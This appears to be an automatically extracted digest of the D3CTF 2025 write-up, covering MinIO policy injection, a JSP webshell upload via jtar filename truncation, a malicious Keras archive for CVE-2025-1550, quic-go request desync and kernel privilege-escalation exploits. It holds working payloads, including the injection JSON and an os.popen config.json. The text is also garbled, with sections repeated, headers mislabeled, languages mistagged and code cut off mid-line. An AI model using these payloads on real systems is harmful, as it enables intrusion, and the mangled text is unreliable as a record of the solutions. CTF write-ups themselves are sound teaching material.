# D3CTF-2025-Official-Writeup-EN

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-38EFA63E43211322`
> Repository: D-3CTF/D3CTF-2025-Official-Writeup
> Original path: D3CTF-2025-Official-Writeup-EN.pdf
> Source: https://github.com/D-3CTF/D3CTF-2025-Official-Writeup/blob/17eb20e5eed7ba0c581cc4b55754ac75128c0460/D3CTF-2025-Official-Writeup-EN.pdf
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `jwt`
**Platform:** D 3 CTF 2025 Official Writeup EN.pdf
**Difficulty:** 

## Description

Challenge repository: https://github.com/kn1l/D3CTF2025-d3invitation This challenge provides the web service and the MinIO api interface.In this challenge, we can upload our ID and an image to generate an invitation.For the storage of images, the application is to use OSS. The workflow of this web application: Generate STS temporary credentials. 1. Upload the image to the MinIO service by STS temporary credentials. 2. Get the image by STS temporary credentials and display it in the invitation. 3. When generating STS temporary credentials, we noticed that the returned is a JWT. After decoding the JWT, we can see that it stores the , which is a string of base64-encoded data. Upon further decod

## Concept

Challenge repository: https://github.com/kn1l/D3CTF2025-d3invitation This challenge provides the web service and the MinIO api interface.In this challenge, we can upload our ID and an image to generate an invitation.For the storage of images, the application is to use OSS. The workflow of this web application: Generate STS temporary credentials. 1. Upload the image to the MinIO service by STS temporary credentials. 2. Get the image by STS temporary credentials and display it in the invitation. 3. When generating STS temporary credentials, we noticed that the returned is a JWT. After decoding the JWT, we can see that it stores the , which is a string of base64-encoded data. Upon further decod

## Objective

Reproduce the documented solution for D3CTF-2025-Official-Writeup-EN and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- d3invitation
- d3jtar
- EXP:
- EXP: (command 2)

## Tools

curl, netcat, python, pwntools, strings, file, openssl, x64dbg, docker, frida, pycryptodome, sage

## Phases

### analysis: d3invitation

Challenge repository: https://github.com/kn1l/D3CTF2025-d3invitation This challenge provides the web service and the MinIO api interface.In this challenge, we can upload our ID and an image to generate an invitation.For the storage of images, the application is to use OSS. The workflow of this web application: Generate STS temporary credentials. 1. Upload the image to the MinIO service by STS temporary credentials. 2. Get the image by STS temporary credentials and display it in the invitation. 3

**Expected:** session_token
...
sessionPolicy
...
sessionPolicy
policy
...
policy
...
object_name
...
object_name
...
object_name
...
JSON
{"object_name":"*\"]},{\"Effect\":\"Allow\",\"Action\":[\"s3:*\"],
\"Resource\":[\"arn:aws:s3:::*"}
...
mc

### analysis: d3jtar

Challenge repository: https://github.com/5i1encee/D3CTF2025-d3jtar In this challenge, an insecure jsp parsing is configured under the route of the website file backup system. Obviously, RCE can be achieved as long as the jsp file is successfully uploaded. However, the backend performs a relatively strict check on the name of the uploaded file. In my expectation, players cannot bypass the check to upload the jsp file by other means. Then, combined with the title of this challenge, we can know tha

**Expected:** view
...
secureUpload
...
jtar
Backup
...
TarOutputStream

### analysis: EXP:

filename payload. sp --> payload.jsp ： 陪 The specific principle can be found in the method of in the jtar source code as shown below. Using to force conversion of unicode file names will cause character truncation, and the file name will change after packaging. https://github.com/kamranzafar/jtar （ ） The unicode characters used to solve the challenge can be obtained by referring to the following script. As long as they can be converted into normal suffixes' ASCII characters, for example, has the

```python
Python
import unicodedata
```

**Expected:** Java

";
}
} catch (Exception e) {
output = "Error executing command: " + e.getMessage();
}
%>
...

Command Output

Executed Command: 

...
getNameBytes
TarHeader
...
(byte)
...
payload.
...
for high in range(0x00, 0xFF + 1):
code_point = (high << 8) | low_byte
try:
char = chr(code_point)
name = unicodedata.name(char)
candidates.append((f"U+{code_point:04X}", char, name))
except ValueError:
continue
return candidates
...
ascii_character = "j" # "s","p"
byte_val = ord(ascii_character)
print(f"Possible original characters ({byte_val}
→ 0x{byte_val &
...
0xFF:02X}
:")
results = reverse_search(byte_val)
for cp, char, name in results:
print(f"{cp}: {char} - {name}")

### analysis: EXP: (command 2)

filename payload. sp --> payload.jsp ： 陪 The specific principle can be found in the method of in the jtar source code as shown below. Using to force conversion of unicode file names will cause character truncation, and the file name will change after packaging. https://github.com/kamranzafar/jtar （ ） The unicode characters used to solve the challenge can be obtained by referring to the following script. As long as they can be converted into normal suffixes' ASCII characters, for example, has the

```python
def reverse_search(byte_value):
low_byte = byte_value & 0xFF
candidates = []
```

**Expected:** Java

";
}
} catch (Exception e) {
output = "Error executing command: " + e.getMessage();
}
%>
...

Command Output

Executed Command: 

...
getNameBytes
TarHeader
...
(byte)
...
payload.
...
for high in range(0x00, 0xFF + 1):
code_point = (high << 8) | low_byte
try:
char = chr(code_point)
name = unicodedata.name(char)
candidates.append((f"U+{code_point:04X}", char, name))
except ValueError:
continue
return candidates
...
ascii_character = "j" # "s","p"
byte_val = ord(ascii_character)
print(f"Possible original characters ({byte_val}
→ 0x{byte_val &
...
0xFF:02X}
:")
results = reverse_search(byte_val)
for cp, char, name in results:
print(f"{cp}: {char} - {name}")

### analysis: CVE-2025-1550.

When keras.models.load_model is called, a malicious keras archive file containing a special causing RCE (Remote Code Execution). The fixed pull can be viewed here: https://app.codecov.io/gh/keras-team/keras/pull/20751 Which means that any module can be loaded. Simply check where the function is called. Load : Call in function : We can echo env var FLAG into index.html to get flag. Simply replace the in a normal keras archive:

**Expected:** config.json
...
_retrieve_class_or_fn
...
os.popen
...
popen
process_node
...
config.json
...
JSON
json
{
"module": "keras.models",
"class_name": "Model",
"config": {
"name": "my_model",
"layers": [
{
"name": "layer_name",
"module": "os",
"class_name": "popen",
"config": "config",
"inbound_nodes": [
{
"args": [
"echo $FLAG > /app/index.html"
],
"kwargs": {}
}
]
}
...
],
"input_layers": "",
"output_layers": ""
}
}

### analysis: tidy quic

Observed Two Phenomena The length of the Body read each time depends on the field of 1. the rather than the actual length. After auditing, it was found that the implement of the field in the structure from is different from the standard Golang implement one, which determined by the header in the HTTP3 , not the actual body length (In HTTP3 we have another way to specify the real content length, the Content-Length header is in fact optional). Although there are some validation, we have a way to m

**Expected:** ContentLength
...
http.Request
...
ContentLength
http.Request
quic-go
...
Content-Length
...
ContentLength
...
Go
package main
...
import (
"bytes"
"crypto/tls"
"fmt"
"github.com/quic-go/quic-go/http3"
"io"
"net/http"
"testing"
)
...
const
url
= "https://target:port"
...
func TestReq(t *testing.T) {
rt := &http3.RoundTripper{TLSClientConfig: &tls.Config{
InsecureSkipVerify: true,
}}
req, err := http.NewRequest("POST",
url
,
bytes.NewReader([]byte("I want 00ag ")))
...
if err != nil {
panic(err)
}
req.Header = http.Header{
"Host": []string{"localhost"},
"Content-Length": []string{"16"},
"User-Agent": []string{"curl/7.64.1"},
}
resp, err := rt.RoundTrip(req)
if err != nil {
fmt.Println(resp, err)
return
}
data, err := io.ReadAll(resp.Body)
if err != nil {
fmt.Println(string(data))
return
}
...
req, err = http.NewRequest("POST",
url
,
bytes.NewReader([]byte("I want fl")))
if err != nil {
panic(err)
}
req.Header = http.Header{
"Host": []string{"localhost"},
"Content-Length": []string{"16"},
"User-Agent": []string{"curl/7.64.1"},
}
resp, err = rt.RoundTrip(req)
fmt.Println(resp, err)
data, _ = io.ReadAll(resp.Body)
fmt.Println(string(data))
}
...
Content-Length
...
quic-go
Content-Lengt

### exploitation: 0x01. Exploitation

As the victim object is in a dedicated , we have to think outside of the box. Hence here comes the cross-cache attack: Heap spray to allocate lots of challenge objects and then free them all to free the • SLUB pages back to the BUDDY Heap spray to allocate the freed pages into another , here we • choose the as the victim at the first stage Free the dangling pointer to challenge object to create UAF on and • allocate again to get two reference on the same object Free one of the reference and real

**Expected:** kmem_cache
...
kmem_cache
...
system V IPC
...
msg_msgseg
...
pipe_buffer
...
msg_msgseg
kmalloc-cg

### analysis: DISABLED

) Manipulate and to gain the arbitrary read & write • capability in the kernel space Here comes the final exploitation, as I do not have too much time on creating this challenge, the final successful rate for this is at approximately (result after more than 1024 times automatic local test) Note that you can improve the speed on uploading the exploit to the remote environment by minimizing the binary with (I use in my test) or purely assembly code if you have enough time :)

```c
C++
#define _GNU_SOURCE
#include 
#include 
#include 
#include 
#include 
#include
```

**Expected:** CONFIG_SLAB_BUCKETS
...
msg_msgseg
pipe_buffer
...
99.32%
...
musl-gcc
x86_64-gentoo-
...
linux-musl-gcc
...
/**
* Kernel Pwn Infrastructures
**/
...
#define SUCCESS_MSG(msg) "\033[32m\033[1m" msg "\033[0m"
#define INFO_MSG(msg) "\033[34m\033[1m" msg "\033[0m"
#define ERROR_MSG(msg) "\033[31m\033[1m" msg "\033[0m"
...
#define log_success(msg) puts(SUCCESS_MSG(msg))
#define log_info(msg) puts(INFO_MSG(msg))
#define log_error(msg) puts(ERROR_MSG(msg))
...
#define KASLR_GRANULARITY 0x10000000
#define KASLR_MASK (~(KASLR_GRANULARITY - 1))
size_t kernel_base = 0xffffffff81000000, kernel_offset = 0;
size_t page_offset_base = 0xffff888000000000, vmemmap_base =
0xffffea0000000000;
...
void err_exit(char *msg)
{
printf(ERROR_MSG("[x] Error at: ") "%s\n", msg);
sleep(5);
exit(EXIT_FAILURE);
}
...
void bind_core(int core)
{
cpu_set_t cpu_set;
...
CPU_ZERO(&cpu_set);
CPU_SET(core, &cpu_set);
sched_setaffinity(getpid(), sizeof(cpu_set), &cpu_set);
...
printf(SUCCESS_MSG("[*] Process binded to core ") "%d\n",
core);
}
...
void get_root_shell(void)
{
if(getuid()) {
log_error("[x] Failed to get the root!");
sleep(5);
exit(EXIT_FAILURE);
}
...
log_success("[+] Successful to get the root.");
log_inf

### analysis: DISABLED (command 2)

) Manipulate and to gain the arbitrary read & write • capability in the kernel space Here comes the final exploitation, as I do not have too much time on creating this challenge, the final successful rate for this is at approximately (result after more than 1024 times automatic local test) Note that you can improve the speed on uploading the exploit to the remote environment by minimizing the binary with (I use in my test) or purely assembly code if you have enough time :)

```c
#include 
#include 
#include 
#include 
#include 
#include
```

**Expected:** CONFIG_SLAB_BUCKETS
...
msg_msgseg
pipe_buffer
...
99.32%
...
musl-gcc
x86_64-gentoo-
...
linux-musl-gcc
...
/**
* Kernel Pwn Infrastructures
**/
...
#define SUCCESS_MSG(msg) "\033[32m\033[1m" msg "\033[0m"
#define INFO_MSG(msg) "\033[34m\033[1m" msg "\033[0m"
#define ERROR_MSG(msg) "\033[31m\033[1m" msg "\033[0m"
...
#define log_success(msg) puts(SUCCESS_MSG(msg))
#define log_info(msg) puts(INFO_MSG(msg))
#define log_error(msg) puts(ERROR_MSG(msg))
...
#define KASLR_GRANULARITY 0x10000000
#define KASLR_MASK (~(KASLR_GRANULARITY - 1))
size_t kernel_base = 0xffffffff81000000, kernel_offset = 0;
size_t page_offset_base = 0xffff888000000000, vmemmap_base =
0xffffea0000000000;
...
void err_exit(char *msg)
{
printf(ERROR_MSG("[x] Error at: ") "%s\n", msg);
sleep(5);
exit(EXIT_FAILURE);
}
...
void bind_core(int core)
{
cpu_set_t cpu_set;
...
CPU_ZERO(&cpu_set);
CPU_SET(core, &cpu_set);
sched_setaffinity(getpid(), sizeof(cpu_set), &cpu_set);
...
printf(SUCCESS_MSG("[*] Process binded to core ") "%d\n",
core);
}
...
void get_root_shell(void)
{
if(getuid()) {
log_error("[x] Failed to get the root!");
sleep(5);
exit(EXIT_FAILURE);
}
...
log_success("[+] Successful to get the root.");
log_inf

### analysis: DISABLED (command 3)

) Manipulate and to gain the arbitrary read & write • capability in the kernel space Here comes the final exploitation, as I do not have too much time on creating this challenge, the final successful rate for this is at approximately (result after more than 1024 times automatic local test) Note that you can improve the speed on uploading the exploit to the remote environment by minimizing the binary with (I use in my test) or purely assembly code if you have enough time :)

```python
/* read start from len to offset, write start from offset */
struct pipe_buffer {
struct page *page;
unsigned int offset, len;
const struct pipe_buf_operations *ops;
unsigned int flags;
unsigned long private;
};
```

**Expected:** CONFIG_SLAB_BUCKETS
...
msg_msgseg
pipe_buffer
...
99.32%
...
musl-gcc
x86_64-gentoo-
...
linux-musl-gcc
...
/**
* Kernel Pwn Infrastructures
**/
...
#define SUCCESS_MSG(msg) "\033[32m\033[1m" msg "\033[0m"
#define INFO_MSG(msg) "\033[34m\033[1m" msg "\033[0m"
#define ERROR_MSG(msg) "\033[31m\033[1m" msg "\033[0m"
...
#define log_success(msg) puts(SUCCESS_MSG(msg))
#define log_info(msg) puts(INFO_MSG(msg))
#define log_error(msg) puts(ERROR_MSG(msg))
...
#define KASLR_GRANULARITY 0x10000000
#define KASLR_MASK (~(KASLR_GRANULARITY - 1))
size_t kernel_base = 0xffffffff81000000, kernel_offset = 0;
size_t page_offset_base = 0xffff888000000000, vmemmap_base =
0xffffea0000000000;
...
void err_exit(char *msg)
{
printf(ERROR_MSG("[x] Error at: ") "%s\n", msg);
sleep(5);
exit(EXIT_FAILURE);
}
...
void bind_core(int core)
{
cpu_set_t cpu_set;
...
CPU_ZERO(&cpu_set);
CPU_SET(core, &cpu_set);
sched_setaffinity(getpid(), sizeof(cpu_set), &cpu_set);
...
printf(SUCCESS_MSG("[*] Process binded to core ") "%d\n",
core);
}
...
void get_root_shell(void)
{
if(getuid()) {
log_error("[x] Failed to get the root!");
sleep(5);
exit(EXIT_FAILURE);
}
...
log_success("[+] Successful to get the root.");
log_inf

### analysis: 0x00. Introduction

In this challenge we created a kernel module named , which can provide users with functionalities to create shared memory. Through the interface we have the following capabilities: Create a new shared memory with specific size • Bind to an existed shared memory • Unbind from current shared memory • Delete an existed shared memory • And to access the shared memory, we can map the file descriptor after binding it, where the vulnerability locates. Due to the lack of checking on the bound of , an at

**Expected:** d3kshrm.ko
...
ioctl()
...
d3kshrm::pages
d3kshrm::pages
...
struct page
...
C
static vm_fault_t d3kshrm_vm_fault(struct vm_fault *vmf)
{
struct d3kshrm_struct *d3kshrm;
struct vm_area_struct *vma;
vm_fault_t res;
...
vma = vmf->vma;
d3kshrm = (struct d3kshrm_struct *) vma->vm_private_data;
...
spin_lock(&d3kshrm->lock);
...
/* vulnerability here */
// if (vmf->pgoff >= d3kshrm->page_nr) {
if (vmf->pgoff > d3kshrm->page_nr) {
res = VM_FAULT_SIGBUS;
goto ret;
}
...
get_page(d3kshrm->pages[vmf->pgoff]);
vmf->page = d3kshrm->pages[vmf->pgoff];
res = 0;
...
ret:
spin_unlock(&d3kshrm->lock);
...
return res;
}

### analysis: CVE-2023-2008

that also abusing out-of-bound page mapping to do the DirtyPage-like attack. Here comes our exploitation strategy: Use page-level heap fengshui to re-arrange page-level memory to put the SLUB • pages of the isolated of the challenge between two SLUB pages of the victim objects. Here we chose the as the victim as it has a pointer to the at the start of the structure, which makes us possible to do the out- of-bound mapping. Open the file with read-only permission and use function to store the • fi

```c
#define _GNU_SOURCE
#include 
#include
```

**Expected:** kmem_cache
...
pipe_buffer
...
struct page
...
splice()
...
pipe_buffer
...
/sbin/poweroff
busybox
...
/etc/init.d/rcS
...
/sbin/poweroff
...
84.63%
...
95%+
...
C
/**
* Copyright (c) 2025 arttnba3 
*
* This work is licensed under the terms of the GNU GPL, version 2
or later.
**/
...
/**
* Kernel Pwn Infrastructures
**/
...
#define SUCCESS_MSG(msg) "\033[32m\033[1m" msg "\033[0m"
#define INFO_MSG(msg) "\033[34m\033[1m" msg "\033[0m"
#define ERROR_MSG(msg) "\033[31m\033[1m" msg "\033[0m"
...
#define log_success(msg) puts(SUCCESS_MSG(msg))
#define log_info(msg) puts(INFO_MSG(msg))
#define log_error(msg) puts(ERROR_MSG(msg))
...
void err_exit(char *msg)
{
printf(ERROR_MSG("[x] Error at: ") "%s\n", msg);
sleep(5);
exit(EXIT_FAILURE);
}
...
void bind_core(int core)
{
cpu_set_t cpu_set;
...
CPU_ZERO(&cpu_set);
CPU_SET(core, &cpu_set);
sched_setaffinity(getpid(), sizeof(cpu_set), &cpu_set);
...
printf(SUCCESS_MSG("[*] Process binded to core ") "%d\n",
core);
}
...
void get_root_shell(void)
{
...
if(getuid()) {
log_error("[x] Failed to get the root!");
sleep(5);
exit(EXIT_FAILURE);
}
...
log_success("[+] Successful to get the root.");
log_info("[*] Execve root shell now.

## Source

- Repository: `D-3CTF/D3CTF-2025-Official-Writeup`
- Path: `D3CTF-2025-Official-Writeup-EN.pdf`
- Commit: `17eb20e5eed7ba0c581cc4b55754ac75128c0460`
- URL: https://github.com/D-3CTF/D3CTF-2025-Official-Writeup/blob/17eb20e5eed7ba0c581cc4b55754ac75128c0460/D3CTF-2025-Official-Writeup-EN.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
